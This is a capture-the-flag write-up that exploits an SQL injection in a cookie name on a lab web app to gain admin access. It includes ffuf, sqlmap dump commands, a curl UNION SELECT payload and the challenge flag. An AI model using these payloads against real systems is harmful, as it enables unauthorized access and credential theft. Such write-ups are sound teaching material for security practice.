# Core Panic

**Objective:** Hack into the administrative interface of "The Gibson" and stop it for good.  
**Vulnerability:** Unauthenticated/Authenticated Blind SQL Injection via HTTP Cookie Name (SQLite).  
**Tools used:** `ffuf`, `sqlmap`, `curl`, Browser DevTools.

## Reconnaissance

Upon visiting the target IP (`http://10.42.77.10`), we are greeted with a standard "Apache2 Debian Default Page". This indicates the main application is hidden.

We perform directory fuzzing using `ffuf`:

```bash
ffuf -u http://10.42.77.10/FUZZ -w /path/to/SecLists/Discovery/Web-Content/common.txt

```

**Discovered endpoints:**

* `index.php` (Home)
* `register.php` (Registration form)
* `login.php` (Login form)
* `user.php` (User dashboard)
* `admin.php` (Returns a 0-byte blank page)

The 0-byte response on `admin.php` suggests an access control check is failing, preventing us from viewing the content.

## Analyzing Application Logic

We register a standard user (e.g., `username: abc`, `password: abc`) via `register.php` and log in. We are redirected to `user.php`, which displays:

> `Logged in as: abc`

Inspecting the browser's DevTools (Application -> Cookies), we observe a cookie assigned to our session:
`Name: username` | `Value: abc`

Unlike standard applications that use secure session tokens (like `PHPSESSID` or JWTs), this application relies entirely on the plaintext `username` cookie.

## Discovering the Vulnerability

Modifying the cookie's *value* (e.g., to `/etc/passwd` or `abc'`) causes the application to crash and return a blank page. This indicates a potential vulnerability. However, standard SQLi payloads against the cookie *value* fail to execute properly.

A critical hint reveals the true nature of the vulnerability: **"SQL injection via cookie name"**.

The backend PHP script parses the raw HTTP Headers and improperly concatenates the **key/name** of the cookie directly into the SQL query without sanitization:

```sql
-- Speculated Backend Query
SELECT * FROM users WHERE {COOKIE_NAME} = '{COOKIE_VALUE}'

```

## Enumeration with SQLMap

To automate the extraction of the database schema, we utilize `sqlmap`. To target the cookie name specifically, we use the custom injection marker (`*`) directly on the cookie's key:

```bash
sqlmap -u "http://10.42.77.10/user.php" --cookie="username*=1" --level=5 --risk=3 --dbms=sqlite --tables --batch

```

Note: We specify `--dbms=sqlite` to optimize the attack speed.

**SQLMap Results:**

* **DBMS:** SQLite 


* **Injection Type:** Time-based blind & UNION query (4 columns) 


* **Tables:** `sqlite_sequence`, `users` 


We proceed to dump the `users` table:

```bash
sqlmap -u "http://10.42.77.10/user.php" --cookie="username*" --dbms=sqlite -T users --dump --batch
```

**The Plot Twist:**
The dumped `users` table reveals the following structure:

```text
+----+----------+----------+----------+
| id | is_admin | password | username |
+----+----------+----------+----------+
| 1  | 0        | abc      | abc      |
| 2  | 0        | admin    | admin    |
+----+----------+----------+----------+

```

Every user in the database has `is_admin = 0`. **The real administrator does not exist in the database.** Therefore, cracking or extracting an admin password is a dead end.

## Memory Spoofing via UNION SELECT

Since there is no actual admin in the database, we must trick `admin.php` into believing we are an admin by fabricating a database record on the fly. We achieve this using a `UNION SELECT` injection.

We know from `sqlmap` that the backend query expects 4 columns. We need to craft a query that returns a row where `is_admin = 1`.

**The crafted payload:**

```sql
username UNION SELECT 1, 1, 'admin', 'admin'-- 
```

**Bypassing Web Server Quirks:**
We cannot send this payload via the browser because PHP/Apache automatically converts spaces (` `) in cookie names into underscores (`_`), breaking the SQL syntax (e.g., `username_UNION_SELECT...`).

To bypass this, we use the command-line tool `curl` and manually URL-encode the spaces (`%20`) in our Cookie header:

```bash
curl -i -s http://10.42.77.10/admin.php -H "Cookie: username%20UNION%20SELECT%201,1,'admin','admin'--%20=1"
```

**Execution Flow:**

1. The backend parses the query as: `SELECT * FROM users WHERE username UNION SELECT 1,1,'admin','admin'-- = '1'`
2. The left side of the `UNION` looks for a column named `username` matching nothing (or errors out gracefully).
3. The right side constructs a fake row: `id=1`, `is_admin=1`, `password='admin'`, `username='admin'`.
4. `admin.php` validates the returned row, sees `is_admin == 1`, and grants access.

**Flag:** `RMCTF{c0r3-p4n1c-7074l-m3l7d0wn!!}`